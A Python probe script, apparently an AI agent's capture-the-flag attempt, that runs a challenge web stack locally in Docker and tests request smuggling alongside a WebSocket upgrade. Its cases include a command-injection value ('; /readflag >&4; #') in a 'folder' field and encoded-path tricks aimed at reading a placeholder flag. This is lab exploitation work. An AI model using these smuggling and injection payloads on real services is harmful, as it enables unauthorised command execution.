#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import os
import socket
import subprocess
import time
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "upgrade_head_smuggling_probe"
BASE_PATH = CHAL / "solve" / "attempt-codex-09" / "raw_upgrade_proxy_probe.py"
LOCAL_FLAG = "NHNC{HEAD_SMUGGLE_LOCAL_FLAG_1783296124}"


def load_base():
    spec = importlib.util.spec_from_file_location("raw_upgrade_base_for_head_smuggle", BASE_PATH)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot import {BASE_PATH}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCK = OUT / "sock" / "whws.sock"
    mod.NAME = "whcms-codex10-head-smuggle"
    return mod


def start_stack_with_mounted_pkg_cache(base, port: int) -> subprocess.Popen:
    base.run(["docker", "rm", "-f", base.NAME], timeout=15)
    cache_root = OUT / "pkg-cache"
    home_root = OUT / "home"
    cache_root.mkdir(parents=True, exist_ok=True)
    home_root.mkdir(parents=True, exist_ok=True)
    script = f"""
set -euo pipefail
cp /work/{base.INNER.relative_to(base.CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{base.SOCK.relative_to(base.CHAL)}
printf '%s\\n' '{LOCAL_FLAG}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/work/{base.SOCK.relative_to(base.CHAL)}
export HOME=/work/{home_root.relative_to(base.CHAL)}
export XDG_CACHE_HOME=/work/{cache_root.relative_to(base.CHAL)}
export PKG_CACHE_PATH=/work/{cache_root.relative_to(base.CHAL)}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms "$HOME" "$XDG_CACHE_HOME" "$PKG_CACHE_PATH"
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms "$HOME" "$XDG_CACHE_HOME" "$PKG_CACHE_PATH"
gosu whcms env HOME="$HOME" XDG_CACHE_HOME="$XDG_CACHE_HOME" PKG_CACHE_PATH="$PKG_CACHE_PATH" /app/bin/whcms-signer >/work/{base.rel(OUT / 'signer.stdout')} 2>/work/{base.rel(OUT / 'signer.stderr')} &
gosu whcms /tmp/whws_inner >/work/{base.rel(OUT / 'whws.stdout')} 2>/work/{base.rel(OUT / 'whws.stderr')} &
gosu whcms env HOME="$HOME" XDG_CACHE_HOME="$XDG_CACHE_HOME" PKG_CACHE_PATH="$PKG_CACHE_PATH" /app/bin/whcms-web >/work/{base.rel(OUT / 'web.stdout')} 2>/work/{base.rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        base.NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{base.CHAL}:/work",
        "-v",
        f"{base.RUNTIME / 'data'}:/app/data",
        "-v",
        f"{base.RUNTIME / 'config'}:/app/config",
        "-v",
        f"{base.RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{base.RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{base.RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        base.IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=base.docker_env(),
    )


def ws_frame(payload: bytes, opcode: int = 1, mask: bytes = b"HED!") -> bytes:
    n = len(payload)
    head = bytes([0x80 | opcode])
    if n < 126:
        head += bytes([0x80 | n])
    elif n < 65536:
        head += bytes([0x80 | 126]) + n.to_bytes(2, "big")
    else:
        head += bytes([0x80 | 127]) + n.to_bytes(8, "big")
    return head + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))


def read_available(sock: socket.socket, seconds: float = 1.3) -> bytes:
    sock.setblocking(False)
    deadline = time.time() + seconds
    chunks: list[bytes] = []
    while time.time() < deadline:
        try:
            chunk = sock.recv(16384)
            if not chunk:
                break
            chunks.append(chunk)
        except BlockingIOError:
            time.sleep(0.025)
        except OSError:
            break
    sock.setblocking(True)
    return b"".join(chunks)


def make_upgrade(path: str, extra_headers: list[str] | None = None) -> bytes:
    key = base64.b64encode(os.urandom(16)).decode()
    headers = [
        f"GET {path} HTTP/1.1",
        "Host: 127.0.0.1",
        "Connection: keep-alive, Upgrade",
        "Upgrade: websocket",
        f"Sec-WebSocket-Key: {key}",
        "Sec-WebSocket-Version: 13",
    ]
    headers.extend(extra_headers or [])
    return ("\r\n".join(headers) + "\r\n\r\n").encode()


def do_case(port: int, label: str, path: str, head: bytes, follow: bytes = b"") -> dict:
    raw = b""
    error = ""
    sent_len = len(head)
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
            sock.settimeout(4.0)
            sock.sendall(make_upgrade(path) + head)
            raw += read_available(sock, 1.1)
            if follow:
                time.sleep(0.05)
                sock.sendall(follow)
                sent_len += len(follow)
                raw += read_available(sock, 1.2)
    except OSError as exc:
        error = repr(exc)
    headers, _, body = raw.partition(b"\r\n\r\n")
    text = raw.decode("utf-8", "replace")
    return {
        "label": label,
        "path": path,
        "sent_len": sent_len,
        "error": error,
        "raw_len": len(raw),
        "status_line": headers.splitlines()[0].decode("utf-8", "replace") if headers else "",
        "response_prefix": text[:1400],
        "body_prefix": body[:800].decode("utf-8", "replace"),
        "has_101": b" 101 " in raw or b"101 Switching" in raw,
        "has_ready": b'"type":"ready"' in raw,
        "has_auth_false": b'"ok":false' in raw,
        "has_not_allowed": b"not allowed" in raw,
        "has_process_ok": b'"type":"process","ok":true' in raw or b'"ok":true' in raw,
        "has_local_flag": LOCAL_FLAG.encode() in raw or b"HEAD_SMUGGLE_LOCAL_FLAG" in raw,
        "has_flag_like": b"NHNC{" in raw,
    }


def main() -> int:
    base = load_base()
    base.prepare()
    port = base.free_port()
    proc = start_stack_with_mounted_pkg_cache(base, port)
    nonce = f"codex10head{int(time.time())}"
    benign_msg = json.dumps({"type": "message", "text": nonce}, separators=(",", ":")).encode()
    proc_msg = json.dumps({"type": "process", "name": nonce, "folder": nonce}, separators=(",", ":")).encode()
    proc_flag = json.dumps(
        {
            "type": "process",
            "name": nonce,
            "folder": f"codex10; /readflag >&4; # {nonce}",
        },
        separators=(",", ":"),
    ).encode()
    auth_false = json.dumps({"type": "auth", "token": "bad.bad.bad"}, separators=(",", ":")).encode()
    try:
        base.wait_ready(proc, port)
        # Replace the base local flag with this script's nonce-gated flag.
        base.run(
            [
                "docker",
                "exec",
                base.NAME,
                "bash",
                "-lc",
                f"printf '%s\\n' {json.dumps(LOCAL_FLAG)} >/flag.txt; chown root:root /flag.txt; chmod 0400 /flag.txt",
            ],
            timeout=10,
        )
        cases = [
            ("head raw message newline", "/ws", benign_msg + b"\n", b""),
            ("head raw process newline", "/ws", proc_msg + b"\n", b""),
            ("head raw process readflag newline", "/ws", proc_flag + b"\n", b""),
            ("head framed message", "/ws", ws_frame(benign_msg), b""),
            ("head framed process", "/ws", ws_frame(proc_msg), b""),
            ("head framed process readflag", "/ws", ws_frame(proc_flag), b""),
            ("head authfalse plus process", "/ws", ws_frame(auth_false) + ws_frame(proc_flag), b""),
            ("head partial then follow process", "/ws", ws_frame(proc_flag)[:6], ws_frame(proc_flag)[6:]),
            ("root head framed process", "/", ws_frame(proc_flag), b""),
            ("absolute ws head framed process", "http://127.0.0.1/ws", ws_frame(proc_flag), b""),
            ("encoded ws head framed process", "/%77%73", ws_frame(proc_flag), b""),
        ]
        rows = [do_case(port, *case) for case in cases]
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except Exception:
            proc.kill()

    summary = {
        "nonce": nonce,
        "local_flag": LOCAL_FLAG,
        "case_count": len(rows),
        "accepted_101": [r["label"] for r in rows if r["has_101"]],
        "ready_labels": [r["label"] for r in rows if r["has_ready"]],
        "auth_false_labels": [r["label"] for r in rows if r["has_auth_false"]],
        "not_allowed_labels": [r["label"] for r in rows if r["has_not_allowed"]],
        "process_ok_labels": [r["label"] for r in rows if r["has_process_ok"]],
        "flag_like_labels": [r["label"] for r in rows if r["has_flag_like"]],
        "local_flag_labels": [r["label"] for r in rows if r["has_local_flag"]],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
